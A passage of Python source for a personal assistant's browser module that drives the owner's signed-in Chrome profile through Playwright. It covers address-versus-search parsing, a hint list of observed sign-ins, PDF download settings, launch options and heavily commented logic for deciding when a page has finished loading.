            encoding="utf-8", private=True,
        )
    except OSError:
        pass
    return kept


def search_logged_in_hosts() -> set[str]:
    try:
        raw = search_logins_file().read_text(encoding="utf-8")
    except OSError:
        return set()
    return {line.strip() for line in raw.splitlines() if line.strip()}


def enabled() -> bool:
    return os.environ.get("AISH_BROWSER", "1") not in ("0", "false", "no")


def stealth() -> bool:
    return os.environ.get("AISH_BROWSER_STEALTH", "1") not in ("0", "false", "no")


def is_preview() -> bool:
    return os.environ.get("AISH_PREVIEW", "") not in ("", "0", "false", "no")


def unavailable_reason() -> str:
    """"" when a browser read can be attempted, else why it cannot."""
    if not enabled():
        return "the browser reader is switched off (AISH_BROWSER=0)"
    if is_preview():
        # `scripts/aish-preview.sh` points preview at PROD's AISH_STATE_DIR on
        # purpose, so preview would share this profile — the owner's LIVE
        # signed-in sessions. Preview is exactly where half-finished branches
        # and experimental content get exercised, which is the last place that
        # should be able to act as them, or to edit logins.txt and change what
        # production gates. The profile is not branch-safe, so preview does not
        # get one.
        return (
            "the browser is disabled on preview — it would share production's "
            "profile, and with it your live signed-in sessions"
        )
    try:
        import playwright  # noqa: F401
    except ImportError:
        return "Playwright is not installed (uv sync)"
    return ""


# ------------------------------------------------------------------ logins

# Where a bare phrase goes. Owned HERE rather than in `web.py` because this is
# what an address bar does, and `web` already imports this module — the other
# direction would be a cycle. `web.SEARCH_ENGINE_URL` is this constant.
SEARCH_URL = "https://www.google.com/search?q={q}"

# A thing that could be a host: labels, an optional port, an optional path. The
# last label must START WITH A LETTER, which is what keeps `3.14` and `1.5` out
# — Chrome searches for those, and so does this.
_LOOKS_LIKE_HOST = re.compile(
    r"^[\w-]+(\.[\w-]+)*\.[A-Za-z][\w-]*(:\d+)?([/?#].*)?$"
)
_IS_IPV4 = re.compile(r"^\d{1,3}(\.\d{1,3}){3}(:\d+)?([/?#].*)?$")
_IS_LOCAL = re.compile(r"^localhost(:\d+)?([/?#].*)?$", re.I)


def as_address(text: str) -> str:
    """What the owner typed, as the thing to navigate to — address OR search.

    The address bar in every browser he uses takes both, and this one took only
    addresses: typing `krzyżacy 1960 obsada` became `https://krzyżacy 1960
    obsada`, which Chrome refuses, so the view came back blank. Searching from
    aish's browser meant knowing to type the whole google.com/search URL by
    hand.

    Deciding between them is a HEURISTIC and there is no version that is not.
    The rules are Chrome's, in the order that matters: an explicit http(s)
    scheme is an address and nothing else is inspected; anything with
    whitespace in it is a search, because no address has a space; a bare
    `localhost`, an IPv4 address, or something shaped like a dotted host with a
    port or path is an address; everything else is a search. That last default
    is the one that matters — a single unrecognised word is far more often
    something he wants to look up than a hostname he wants to visit."""
    text = (text or "").strip()
    if not text:
        return ""
    if text.startswith(("http://", "https://")):
        return text
    if not text.split() or len(text.split()) > 1:
        return SEARCH_URL.format(q=urllib.parse.quote_plus(text))
    if _IS_LOCAL.match(text) or _IS_IPV4.match(text):
        # http, not https: a box on the LAN — his Home Assistant, aish's own
        # web app — is almost never served over TLS, and https there fails
        # rather than falling back.
        return "http://" + text
    if _LOOKS_LIKE_HOST.match(text):
        return "https://" + text
    return SEARCH_URL.format(q=urllib.parse.quote_plus(text))


def host_of(url: str) -> str:
    """Bare hostname, `www.` stripped, lowercased. "" when unparseable."""
    try:
        host = (urllib.parse.urlsplit(url).hostname or "").lower()
    except ValueError:
        return ""
    return host[4:] if host.startswith("www.") else host


def seen_signed_in() -> set[str]:
    """Hosts aish has WATCHED a sign-in succeed at.

    Not a claim anybody makes — a record of something observed, and the
    difference is the whole point. Its predecessor, `logins.txt`, was a list
    the owner asserted, and it was wrong in both directions at once: it held
    `netflix.com`, `airbnb.com` and a typo'd `imbd.com` he had merely browsed
    past, each costing a Chrome launch and an approval card on every later
    read, while sites he really was signed into were missing — so a read of
    one fetched the logged-out page and handed it back as his account.

    Three separate incidents are recorded above of that list being written
    wrongly (on visit, on close, and as a whole browsing history under one
    batch yes), and they share one cause: **a human fact was being guessed at
    by a heuristic, then stored as though it had been established.** So the
    store stays and the WRITER changes. Every entry here traces to an event
    aish saw happen: a rendered page that stopped asking for a password, a
    credential replay that worked, a sign-in typed in the remote view.

    It is a HINT and never an authority. Nothing gates on it and no claim to
    the owner rests on it; a wrong entry costs one wasted Chrome launch, never
    a false statement about his accounts. The live page is the truth."""
    try:
        raw = seen_file().read_text(encoding="utf-8")
    except OSError:
        return set()
    return {line.strip() for line in raw.splitlines() if line.strip()}


def note_signed_in(url: str) -> None:
    """Remember that a page at this host came back SIGNED IN.

    The only writer. Called from the read path when a render produced a page
    that is not asking for a password, and from the view when a sign-in was
    watched happening."""
    host = host_of(url)
    if not host:
        return
    known = seen_signed_in()
    if host in known:
        return
    try:
        atomic_write.publish(
            seen_file(), "\n".join(sorted(known | {host})) + "\n",
            encoding="utf-8", private=True,
        )
    except OSError:  # bookkeeping — a read must not fail because a hint did not save
        pass


def note_signed_out(url: str) -> None:
    """Drop a host that has just proved it is NOT signed in.

    The hint demotes itself, which is what keeps it from rotting into the thing
    it replaced. A page that came back asking for a password is proof."""
    host = host_of(url)
    known = seen_signed_in()
    if not host or host not in known:
        return
    try:
        atomic_write.publish(
            seen_file(), "\n".join(sorted(known - {host})) + "\n",
            encoding="utf-8", private=True,
        )
    except OSError:
        pass


def _remember_logins(hosts: set[str], *, cold: bool = False) -> None:
    if not hosts:
        return
    path = search_logins_file() if cold else seen_file()
    known = search_logged_in_hosts() if cold else seen_signed_in()
    atomic_write.publish(
        path, "\n".join(sorted(known | hosts)) + "\n",
        encoding="utf-8", private=True,
    )


def _note_view_sign_in(owner: Any, url: str) -> None:
    """Record a sign-in WATCHED in the remote view against the profile the view
    was driving.

    The owner's record routes his `read_url` of that host into his own
    cookie-carrying profile, so a sign-in made in the search profile
    (`/browser anon`) must never land there: it used to, which sent his reads
    of a site through a session he had only established as nobody, and left
    the search profile's own record permanently empty."""
    if not getattr(owner, "view_cold", False):
        note_signed_in(url)
        return
    host = host_of(url)
    if not host:
        return
    try:
        _remember_logins({host}, cold=True)
    except OSError:  # bookkeeping — a frame must not fail because a note did not save
        pass


def forget_login(host: str) -> bool:
    """Forget what aish has observed about a site.

    Drops the observed-sign-in hint and stops routing the host through his
    profile (#283 — forgetting used to remove the approval card and leave the
    capability, which is exactly backwards).

    It does NOT clear cookies: the session is his to end, at the site. Nor does
    it stop aish noticing next time. That is the point of a hint rather than a
    record — if he is still signed in, the very next read will see it and the
    entry comes back, because the page is the truth and this file is only a
    memory of what the page last said."""
    host = host_of("https://" + host) or host.strip().lower()
    known = seen_signed_in()
    forgot = host in known
    if forgot:
        atomic_write.publish(
            seen_file(), "\n".join(sorted(known - {host})) + "\n",
            encoding="utf-8", private=True,
        )
    # Per-process: the running server's routing table, not a file.
    if host in BROWSER_HOSTS:
        BROWSER_HOSTS.discard(host)
        forgot = True
    return forgot


# ------------------------------------------------------- the owner thread

def _prefer_pdf_download(profile: Path) -> None:
    """Make Chrome DOWNLOAD a PDF instead of opening it in its own viewer (#3).

    eon and a great many portals serve an invoice as an inline
    `application/pdf`; Chrome then renders it in the PDF viewer and the file is
    never saved, so the model has to notice the viewer and press its OWN
    Download button — flaky, and frequently it just doesn't. A saved file is
    the deliverable this feature is for: it lands in the downloads dir, reads
    with `read_pdf`, and can be handed to the owner. `read_url`'s anonymous
    opener already gets the file every time; this makes the DRIVEN browser
    consistent with it. The pref is merged into the profile's Preferences —
    never overwritten, the profile holds the owner's real settings — before
    launch, which is when Chrome reads it. Verified: an inline PDF then fires a
    download and the viewer never opens."""
    prefs_path = profile / "Default" / "Preferences"
    try:
        prefs = json.loads(prefs_path.read_text()) if prefs_path.exists() else {}
    except (ValueError, OSError):
        prefs = {}
    if not isinstance(prefs, dict):
        prefs = {}
    plugins = prefs.get("plugins")
    if not isinstance(plugins, dict):
        plugins = {}
        prefs["plugins"] = plugins
    if plugins.get("always_open_pdf_externally") is True:
        return
    plugins["always_open_pdf_externally"] = True
    try:
        prefs_path.parent.mkdir(parents=True, exist_ok=True)
        prefs_path.write_text(json.dumps(prefs))
    except OSError:  # a profile we cannot write keeps the viewer; not fatal
        pass


# EXPERIMENT hook (2026-10-13). booksy.com refuses the token from a challenge
# the owner solves by hand in aish's Chrome, and accepts the same sign-in in a
# plain Chrome on the same profile. Playwright adds ~25 optional switches that
# DISABLE browser features (field trials, background networking, a list of
# named features including ThirdPartyStoragePartitioning) — a challenge's
# in-page work could run differently under them. This file, absent by
# default, launches the owner's profile without them so that can be measured
# one sign-in at a time: {"bare": true} drops them all; "keep" re-adds named
# switches, which is how the list is halved. Shown by `/browser` while present.
_BARE_REQUIRED = ["--use-mock-keychain", "--password-store=basic", "--no-first-run",
                  "--no-default-browser-check"]


def launch_experiment_path() -> Path:
    return state_dir() / "browser" / "launch-experiment.json"


def launch_experiment() -> list[str] | None:
    """The switches to re-add in a bare launch, or None when no experiment
    is on. An unreadable file is no experiment — the launch stays normal."""
    try:
        spec = json.loads(launch_experiment_path().read_text())
    except (OSError, ValueError):
        return None
    if not isinstance(spec, dict) or spec.get("bare") is not True:
        return None
    keep = spec.get("keep") or []
    return [str(s) for s in keep if isinstance(s, str) and s.startswith("--")]


async def _launch(
    playwright: Any,
    *,
    args: list[str],
    profile: Path | None = None,
    viewport: dict | None = None,
    device_scale_factor: float | None = None,
) -> Any:
    profile = profile or profile_dir()
    profile.mkdir(parents=True, exist_ok=True)
    _prefer_pdf_download(profile)
    launch_args = list(args)
    omit: list[str] | bool = []
    if stealth():
        launch_args += _STEALTH_ARGS
        omit = list(_STEALTH_OMIT)
    experiment = launch_experiment() if profile == profile_dir() else None
    if experiment is not None:
        # Playwright's optional switches all go; the profile, the control
        # connection and the cookie encryption the profile was written with
        # stay, or the owner's sessions would become unreadable.
        omit = True
        launch_args = [
            f"--user-data-dir={profile}", "--remote-debugging-pipe",
            *_BARE_REQUIRED, *experiment, *launch_args, "about:blank",
        ]
    return await playwright.chromium.launch_persistent_context(
        str(profile),
        channel="chrome",  # the real Chrome already on this Mac, not a bundled build
        headless=False,  # headless is what these sites actually block
        args=launch_args,
        ignore_default_args=omit,
        viewport=viewport,  # None = the real window size, for reads
        device_scale_factor=device_scale_factor,
        # TRUE since #237: the document at the end of a signed-in flow is
        # frequently the whole point ("Pobierz e-fakturę"), and the anonymous
        # opener behind read_pdf could never fetch one. A download with no
        # handler is written to a temp dir Playwright discards with the context,
        # so this costs a read path nothing.
        accept_downloads=True,
    )


# The image a page DECLARES as its subject, absolutised in the page itself so
# a site-relative og:image arrives usable. Mirrors web._IMAGE_META: show_image
# needs a real URL or the model starts inventing them (docs/agent-core.md).
_IMAGES_JS = """() => {
  const keys = ['og:image', 'og:image:url', 'og:image:secure_url', 'twitter:image'];
  const out = [];
  for (const m of document.querySelectorAll('meta')) {
    const key = (m.getAttribute('property') || m.getAttribute('name') || '').toLowerCase();
    const content = (m.getAttribute('content') || '').trim();
    if (!keys.includes(key) || !content) continue;
    try {
      const full = new URL(content, location.href).href;
      if (full.startsWith('http') && !out.includes(full)) out.push(full);
    } catch (e) { /* an unparseable content attribute is simply not an image */ }
  }
  return out;
}"""


# How long to keep waiting for a page to STOP changing before capturing it.
# The owner proved this one with paired screenshots: a partially-rendered page,
# then the finished page — with no navigation between them, only another frame.
# A fixed sleep cannot work, because "loaded" is not a duration: it is a
# property of the page, and a login step that swaps its whole panel takes as
# long as it takes.
SETTLE_MAX_MS = 6000
SETTLE_QUIET_MS = 350
# What a FIRST frame waits. Long enough to skip the flash of an empty document,
# short enough that the owner sees something happen: waiting the full settle
# before showing anything read as "nothing is happening", and a picture that
# arrives late is worth less than a picture that arrives now and is corrected.
FIRST_FRAME_MS = 450

# --------------------------------------------- watching a page that is not done
#
# `_settle` asks "has the DOM stopped changing?" as a stand-in for "is the page
# finished?", and a SPINNER is exactly where those two part company: the page is
# stating that it is unfinished, while its DOM sits perfectly still and the
# animation runs in CSS. The strongest evidence a page is NOT ready reads to a
# quiescence test as the strongest evidence that it is. One correction was then
# spent on the spinner and nobody looked again, so the owner tapped the page to
# force another frame — which is the whole reason this exists.
#
# The fix is not a better guess at when a page is done. It is to stop guessing
# and keep LOOKING, cheaply, for a bounded while. So the two halves that used to
# be fused into one expensive operation are split:
#
#   the probe    ~5 ms, nothing over the wire   "did anything actually happen?"
#   the capture  ~200 ms, ~40 KB                the picture itself
#
# The probe reports ACTIVITY rather than a verdict; `watch_step` turns activity
# into a decision. Nothing here has to recognise a spinner, which is the part no
# heuristic does reliably — aish's text-based `browse.still_loading` catches one
# with a label and misses a bare CSS donut, which is most of them.
#
# Installed lazily BY the probe rather than through `add_init_script`, so it
# self-heals across a navigation (a new document has no `window.__aish_watch`)
# and works on a view that was already open when this shipped.
_WATCH_JS = """() => {
  let w = window.__aish_watch;
  if (!w) {
    // `kinds` and `meaningful` are RECORD ONLY (#351). The settle bar does not
    // read them and must not start: 69% of a driven action's time is this wait,
    // and the question they exist to answer — was the page finishing a fare
    // table, or ticking a carousel? — is one no argument should settle. Measure
    // first, across real sessions, then decide.
    w = window.__aish_watch = { gen: 0, at: Date.now(), kinds: {}, meaningful: 0 };
    const tally = (k) => { w.kinds[k] = (w.kinds[k] || 0) + 1; };
    // `counts` decides whether this is MOVEMENT — whether it resets the quiet
    // clock the settle waits on — and `real` decides whether it was CONTENT.
    // They are separate because the first is behaviour and the second is a
    // record, and conflating them is how a measurement becomes a change.
    //
    // **Attributes tally but do NOT count.** They were not observed at all
    // before #351, so a class toggling on an animating element never reset this
    // clock. Letting the new observer bump it would make every settle on an
    // animated page run to `WATCH_MAX_MS` — a measurement that made the thing
    // it measured slower, and in the exact direction the work is trying to go.
    const bump = (k, counts, real) => {
      tally(k);
      if (counts) { w.gen++; w.at = Date.now(); }
      if (real) w.meaningful = Date.now();
    };
    // The same three signals `_settle` calls movement, so "quiet" means one
    // thing in this file and not two.
    new MutationObserver((records) => {
      for (const r of records) {
        const k = r.type === 'childList' ? 'childList'
                : r.type === 'characterData' ? 'characterData' : 'attributes';
        // Nodes arriving or text changing is CONTENT and is movement, exactly
        // as before. An attribute changing is neither — it is counted so the
        // record can say how noisy the page was, and nothing else.
        const content = k !== 'attributes';
        bump(k, content, content);
      }
    }).observe(document.documentElement,
      { childList: true, subtree: true, characterData: true, attributes: true });
    // And the one `_settle` cannot have, because it only ever looked once: a
    // RESPONSE ARRIVING. This is the edge a spinner turns off on, and it is the
    // only signal for a lazily loaded image, which changes an existing `src`
    // rather than adding any node at all — the scroll half of the same bug.
    try {
      new PerformanceObserver((list) => {
        for (const e of list.getEntries()) {
          const t = e.initiatorType || 'other';
          // Every resource still COUNTS as movement, exactly as before — this
          // is the signal a spinner turns off on and the one #251 was built
          // around. Only the `real` half is new: a fetch answering is the page
          // getting content; an image, a stylesheet or a beacon landing is not
          // what a read is waiting for, and the gap between the two is what
          // #351 is trying to size.
          bump('res:' + t, true, t === 'xmlhttprequest' || t === 'fetch');
        }
      }).observe({ type: 'resource', buffered: false });
    } catch (e) { /* an engine without it simply watches the DOM alone */ }
  }
  return { gen: w.gen, quiet: Date.now() - w.at,
           kinds: w.kinds,
           meaningful_ago: w.meaningful ? Date.now() - w.meaningful : -1,
           ready: document.readyState === 'complete' };
}"""

# The bounds. A page that never goes quiet must cost a KNOWN amount.
WATCH_POLL_MS = 350       # how often to ask; the ask is ~5 ms of work
WATCH_QUIET_MS = 350      # the same stillness `_settle` calls settled
WATCH_MIN_GAP_MS = 1_000  # never capture faster than this
WATCH_MAX_MS = 15_000     # a load slower than this is not an interaction any more
# How long a page must be CONTINUOUSLY still before the watcher believes nothing
# else is coming. Letting go the moment a page is quiet was the first version of
# this and it reintroduced the exact bug: a spinner's contents landed three
# seconds after the frame, by which time the watcher had already quit at its
# first quiet poll. Verified against real Chrome — the whole premise here is
# that arrival is LATE, so stillness now says nothing about stillness later.
# Every arrival resets it, so a page that loads in stages is followed to the
# ceiling; a page that is genuinely done costs a dozen probes and no bytes.
WATCH_SETTLED_MS = 5_000
# What bounds an animated page (#223): a carousel or a ticker mutates forever, so
# the cap — on CAPTURES, not on sends, or identical bytes would loop for free —
# is the difference between a few extra frames and an open-ended stream.
WATCH_MAX_CAPTURES = 3
# How often to LOOK when the probe cannot see: a page with child frames whose
# insides `_WATCH_JS` never observes (see `watch_step`'s `blind`).
WATCH_BLIND_LOOK_MS = 1_500


def page_is_done(
    *, quiet_ms: float, ready: bool, still_for: float = WATCH_SETTLED_MS
) -> bool:
    """Has this page finished changing?

    ONE definition, for both things that need to know (#251). The owner's
    screen and the model's read ask exactly this question and would drift apart
    the moment each answered it for itself — the view would call a page
    finished while a read was still waiting on it, and only one of them could
    be right.

    What differs between them is not the question but the BAR: how long a page
    must have been continuously still before stillness is believed. The view
    can afford a high one, because waiting costs it nothing but polls, and it
    already has a picture on screen. An ordinary read cannot — most pages it
    reads finished long ago, and paying seconds on each of them would be paid
    on every read of the day. So the bar is the parameter, and the rule is not.

    `ready` is load-bearing and not decoration: a document still parsing is not
    a finished page however still it looks."""
    return bool(ready and quiet_ms >= still_for)


def watch_step(
    *,
    moved: bool,
    quiet_ms: float,
    ready: bool,
    elapsed_ms: float,
    since_capture_ms: float,
    captured: int,
    unknown: bool = False,
    blind: bool = False,
) -> str:
    """Should the watcher capture again, keep waiting, or let go?

    `"wait"`, `"capture"`, `"last"` (capture, then stop) or `"stop"`. Pure, so
    the whole policy is testable with no browser and no clock — which matters
    more here than usual, because every case it decides is a case that only
    shows up on a real site at a real speed.

    `moved` is relative to the frame the owner is LOOKING AT, not to the last
    poll: that is the only comparison that answers "is the picture on their
    screen still true?", and it is why a frame carries the generation it was
    captured at."""
    if captured >= WATCH_MAX_CAPTURES:
        return "stop"
    if elapsed_ms >= WATCH_MAX_MS:
        # Out of time. One last look if the page is still moving, so what stays
        # on screen is the freshest thing there was.
        if (moved or unknown) and since_capture_ms >= WATCH_MIN_GAP_MS:
            return "last"
        return "stop"
    if unknown:
        # The page would not answer — mid-navigation, or an error document with
        # no scripting. "Cannot tell" must never be read as "nothing happened",
        # so fall back to what the code did before there was a probe: capture.
        return "capture" if since_capture_ms >= WATCH_MIN_GAP_MS else "wait"
    if moved:
        if since_capture_ms < WATCH_MIN_GAP_MS:
            return "wait"
        # Capture once it holds still, so the frame is not caught mid-paint.
        return "capture" if quiet_ms >= WATCH_QUIET_MS else "wait"
    if blind:
        # The page has child frames, and the probe sees only the top document:
        # a challenge widget's next screen, inside its own iframe, moves
        # nothing it can observe. "Nothing moved" is then not evidence, so
        # LOOK at a steady pace instead — the capture cap bounds it, and an
        # identical picture is never sent.
        return "capture" if since_capture_ms >= WATCH_BLIND_LOOK_MS else "wait"
    # Nothing has changed since the picture they are looking at. Letting go asks
    # a HARDER question than "is it quiet?" — see WATCH_SETTLED_MS.
    return "stop" if page_is_done(quiet_ms=quiet_ms, ready=ready) else "wait"


def already_finished(*, activity: dict | None, requests_in_flight: int) -> bool:
    """Was the page ALREADY finished at the instant it was photographed? (#223)

    An interaction ships a fast frame and then leaves a watcher looking for
    late arrivals. On a page that was already inert when the shutter fell, that
    watcher has nothing to find — so this is the question that lets the caller
    not start one.

    **What it claims, exactly.** At the moment of capture: the page answered
    the probe, the document was `complete`, it had been continuously still for
    at least `WATCH_SETTLED_MS` — the same window the watcher itself requires
    before it lets go — and no request was in flight. That is an observation,
    not a prediction. A `setTimeout` can still repaint afterwards and this will
    have said `True`; on that same evidence the watcher's own first poll
    returns `"stop"`, so it is a case this code never covered rather than one
    it stops covering. What it genuinely gives up is narrower: a repaint that
    lands in the gap before that first poll, driven by a timer rather than by a
    response — the ordinary version of which is ruled out below.

    So the bar is deliberately the WATCHER'S OWN, and never lower. Believing a
    momentarily quiet page is exactly the bug that shipped once and was caught
    only against real Chrome (see `WATCH_SETTLED_MS`), and skipping the watcher
    on that evidence would rebuild it one layer up.

    **The in-flight count is the half that makes the rest safe**, and it is the
    signal the issue named. Stillness is measured from the page's last
    mutation, which may predate the interaction entirely — a click that fires a
    request and mutates nothing yet reads as quiet-for-ten-seconds. A request
    on the wire is the evidence that something is still coming, and it is read
    from OUTSIDE the page (see `_Owner.view_requests`).

    Wrong in the only direction it can afford to be: anything unknown, unquiet
    or unfinished answers `False`, and `False` is the behaviour that shipped."""
    if activity is None:  # the page would not answer — never read as "nothing"
        return False
    if requests_in_flight > 0:
        return False
    return page_is_done(
        quiet_ms=float(activity.get("quiet") or 0),
        ready=bool(activity.get("ready")),
    )


# How many unanswered probes a read waits through before it stops asking. The
# view reads silence as "capture anyway, never miss a frame"; a READ has the
# opposite fallback, because the page that will not run `_WATCH_JS` is the page
# with no scripting — server-rendered, already whole, and never about to spin.
# A couple of polls covers the case that is really a page mid-navigation.
SETTLE_UNKNOWN_TRIES = 3


@dataclass
class Settled:
    """What the wait actually waited for (#348).

    `_settle` is the largest fixed cost in a driven action and it recorded
    nothing, so "where did those nine seconds go?" was unanswerable from a log
    and every proposal to shorten it was an argument rather than a measurement.

    `last_arrival_ms` is the SHADOW measurement, and it is the only field here
    with a decision hanging on it: how long after the wait began the page last
    moved. A release bar shorter than that value would have handed the model a
    page that was still changing — so it says, per real page, what a shorter
    bar would have cost. It is an observation of this wait and never a
    prediction about the next one.

    `released` is why the loop stopped: `quiet` (the bar was met), `timeout`
    (the ceiling), `unknown` (the page stopped answering the probe), `torn` (it
    went away mid-wait), or `quiet_with_traffic` (the bar was met and the grace
    ran out with a request still on the wire — the page may not be finished and
    this says so rather than reporting an ordinary settle). A wait that ended
    for a reason nobody recorded is how a ceiling comes to be read as a
    settle."""

    waited_ms: int = 0
    polls: int = 0
    idle_ms: int = 0          # what `networkidle` alone cost
    # How still the page already was at the first poll. -1 when that poll did
    # not answer: an unknown written down as a zero is the same defect this
    # module fixes everywhere else, and zero here reads as "it had just moved".
    first_quiet_ms: int = -1
    last_arrival_ms: int = -1  # -1 = the page never moved while we watched
    traffic_waited_ms: int = 0  # extra time spent on requests still on the wire
    # The SECOND shadow measurement (#351). `last_arrival_ms` is the last time
    # the page moved AT ALL; this is the last time it moved in a way a reader
    # would call content — nodes arriving, text changing, a fetch answering —
    # as opposed to a class toggling on an animating element or a beacon
    # completing. The gap between the two is the size of the prize: on the
    # 2026-09-02 flight search the settle was 69% of all browser time and every
    # wait was `last_arrival + 5s`, so whether that 5s was spent on a fare table
    # or on a carousel is the whole question. Recorded, never read.
    #
    # **Known limit, and it is why -1 is not "no content".** `_WATCH_JS`
    # installs itself on the FIRST poll, so anything that landed before that is
    # invisible to both fields. Measured on a fixture whose content arrived at
    # 400ms: `kinds` came back `{attributes: 74}` with no `childList` at all,
    # and `last_meaningful_ms` was -1 while the content was plainly on the page.
    # So -1 means *nothing meaningful was seen while we were looking*, which is
    # a weaker claim than it appears and must stay one.
    last_meaningful_ms: int = -1
    # What the page was doing DURING THIS WAIT, tallied — a delta against the
    # counts at the first poll, because `_WATCH_JS` lives as long as the
    # document and its running totals would otherwise attribute every earlier
    # action's churn to the latest one.
    kinds: dict = field(default_factory=dict)
    released: str = "quiet"

    def record(self) -> dict:
        return {
            "waited_ms": self.waited_ms,
            "polls": self.polls,
            "idle_ms": self.idle_ms,
            "first_quiet_ms": self.first_quiet_ms,
            "last_arrival_ms": self.last_arrival_ms,
            "last_meaningful_ms": self.last_meaningful_ms,
            "traffic_waited_ms": self.traffic_waited_ms,
            "kinds": dict(self.kinds),
            "released": self.released,
        }


# How long a settle that has otherwise finished will keep waiting for a request
# the page still has out (#348).
#
# BOUNDED, and that bound is the whole design. The quiet clock already bumps on
# a response ARRIVING, so what this covers is the gap the clock cannot see: a
# request on the wire that has not answered yet, which reads as perfect
# stillness. That gap is a real miss — `_commit_suggestion` reads an
# autocomplete 350ms after the keystrokes, and a debounced fetch is very often
# still out at that point — and it is why this exists.
#
# It is not, however, a licence to wait on traffic indefinitely. A long-poll, an
# SSE stream or an analytics beacon that never completes would otherwise take
# every settle on that page to its ceiling, turning a fix for a fast page into a
# tax on a chatty one. So: two seconds, then let go and SAY SO — `released`
# records `quiet_with_traffic`, which is the honest ending and the one a reader
# needs in order to tell this case from an ordinary settle.
TRAFFIC_GRACE_MS = 2_000


def _outstanding(inflight: Callable[[], int] | None) -> int:
    """How many requests the page has out, or 0 when nobody can say.

    Fails toward NOT waiting, deliberately: an unreadable counter must degrade
    to the behaviour that existed before it — the quiet clock alone — and never
    to a wait that hangs on a number nothing can produce."""
    if inflight is None:
        return 0
    try:
        return max(0, int(inflight()))
    except Exception:  # noqa: BLE001 — a counter that cannot answer says nothing
        return 0


async def _settle(
    page: Any,
    *,
    still_for: float = SETTLE_QUIET_MS,
    timeout_ms: float = SETTLE_MAX_MS,
    inflight: Callable[[], int] | None = None,
    probe: Callable[[], Any] | None = None,
) -> Settled:
    """Wait until the page stops changing, or `timeout_ms`, whichever first.

    Network idle first, because it is the cheapest signal and settles the
    common case on its own. Then the SAME probe the owner's screen watches
    through (`_activity`), polled, and the same `page_is_done` — a read used to
    answer this question for itself with a one-shot MutationObserver, which is
    two definitions of "finished" in one file and only one of them could be
    right.

    **Looking once is what a spinner defeats**, and that is why this became a
    loop. Quiescence stands in for "finished", and a spinner is precisely where
    those part company: the page is stating that it is unfinished while its DOM
    sits perfectly still and the animation runs in CSS. The probe adds the
    signal a single look cannot have — a RESPONSE ARRIVING — and the loop adds
    the one no signal can replace: asking again, because arrival is late.

    `still_for` is the bar, and the caller sets it because the caller knows what
    it just did. A read of a page that finished long ago must not pay seconds
    for the possibility that it did not; a read that follows pressing *Szukaj*
    must.

    `inflight` says how many requests the page has OUT right now, and it is used
    in exactly one direction: to keep waiting. It can never release this
    function sooner than the bar above would have, so no page settles faster
    because of it and the spinner case `WATCH_SETTLED_MS` exists for is
    untouched. The tempting version of this reads "quiet right now, and nothing
    on the wire, therefore done" — that is a SHORTER bar wearing evidence, it
    is the bug that was already fixed once here, and it is not what this is.

    Returns what it waited for. Every caller is free to ignore it — this is a
    record, and nothing about the waiting changed to produce it."""
    seen = Settled()
    began = time.perf_counter()
    try:
        await page.wait_for_load_state("networkidle", timeout=timeout_ms)
    except Exception:  # noqa: BLE001 — a chatty page never goes idle; carry on
        pass
    seen.idle_ms = round((time.perf_counter() - began) * 1000)
    waited = 0.0
    unknown = 0
    traffic_waited = 0.0
    met_the_bar = False
    baseline: dict[str, int] | None = None
    last_gen: int | None = None
    while waited < timeout_ms:
        # The view passes its own probe (`_view_eval`), which reads the same
        # counters from an isolated world the page cannot see.
        state = await (probe() if probe is not None else _activity(page))
        if not isinstance(state, dict):
            state = None
        seen.polls += 1
        if state is None:
            unknown += 1
            if unknown >= SETTLE_UNKNOWN_TRIES:
                seen.released = "unknown"
                break
        else:
            unknown = 0
            quiet = float(state.get("quiet") or 0)
            if seen.polls == 1:
                seen.first_quiet_ms = round(quiet)
            # A generation that moved is the page moving, and it is read from
            # the same counter `page_is_done` reads `quiet` from — so the two
            # can never disagree about whether anything happened.
            gen = state.get("gen")
            if gen is not None:
                if last_gen is not None and int(gen) != last_gen:
                    seen.last_arrival_ms = round(
                        (time.perf_counter() - began) * 1000
                    )
                last_gen = int(gen)
            # Read every poll rather than only at the end: the page can go on
            # changing after the last MEANINGFUL change, which is exactly the
            # gap being measured.
            ago = state.get("meaningful_ago")
            if isinstance(ago, (int, float)) and ago >= 0:
                # `w.meaningful` lives as long as the document, so a content
                # change from BEFORE this wait began comes back as a negative
                # here — and at 1ms before, as exactly -1, colliding with the
                # sentinel. `kinds` got a baseline for this; this needs a floor.
                # Anything earlier than `began` was not seen during THIS wait,
                # which is precisely what -1 means.
                since = round((time.perf_counter() - began) * 1000 - float(ago))
                seen.last_meaningful_ms = since if since >= 0 else -1
            if isinstance(state.get("kinds"), dict):
                # A DELTA over this wait, not the document's running total.
                # `w.kinds` lives as long as the document, so a page driven for
                # ten actions would report every earlier action's churn under
                # the last one — a number that looks per-wait and is not.
                now = {str(k): int(v) for k, v in state["kinds"].items()}
                if baseline is None:
                    baseline = dict(now)
                seen.kinds = {
                    k: n - baseline.get(k, 0)
                    for k, n in now.items()
                    if n - baseline.get(k, 0) > 0
                }
            if page_is_done(
                quiet_ms=quiet,
                ready=bool(state.get("ready")),
                still_for=still_for,
            ):
                # The bar is met. The only question left is whether the page is
                # still waiting on something it asked for — see TRAFFIC_GRACE_MS.
                out = _outstanding(inflight)
                if out and traffic_waited < TRAFFIC_GRACE_MS:
                    # Recorded AFTER the sleep that pays for it, not before: a
                    # `torn` exit on the very next line would otherwise claim a
                    # poll's worth of waiting that never happened.
                    met_the_bar = True
                    traffic_waited += WATCH_POLL_MS
                else:
                    if out:
                        seen.released = "quiet_with_traffic"
                    break
            else:
                # The page moved again. Whatever the bar said a moment ago is
                # no longer what was last SEEN, so a ceiling from here is an
                # ordinary timeout and must not inherit the earlier stillness.
                met_the_bar = False
        try:
            await page.wait_for_timeout(WATCH_POLL_MS)
        except Exception:  # noqa: BLE001 — a page torn down mid-wait is settled
            seen.released = "torn"
            break
        waited += WATCH_POLL_MS
        if met_the_bar:
            seen.traffic_waited_ms = round(traffic_waited)
    else:
        # The ceiling, but not necessarily a page that never settled: if the
        # bar WAS met and the loop kept going only to see traffic out, the
        # honest ending is the one that says so. Reporting `timeout` here would
        # describe a settled page as one that never stopped moving.
        seen.released = "quiet_with_traffic" if met_the_bar else "timeout"
    seen.waited_ms = round((time.perf_counter() - began) * 1000)
    return seen


def _frame_count(page: Any) -> int:
    try:
        return len(page.frames)
    except Exception:  # noqa: BLE001 — cannot count is not "one frame"
        return 2


async def _activity(page: Any) -> dict | None:
    """Read the page's activity counters, installing them if they are not there.

    None means the page would not answer — mid-navigation, a document with no
    scripting, a view being torn down. That is *cannot tell*, and it is never to
    be read as *nothing happened*: see `watch_step`."""
    try:
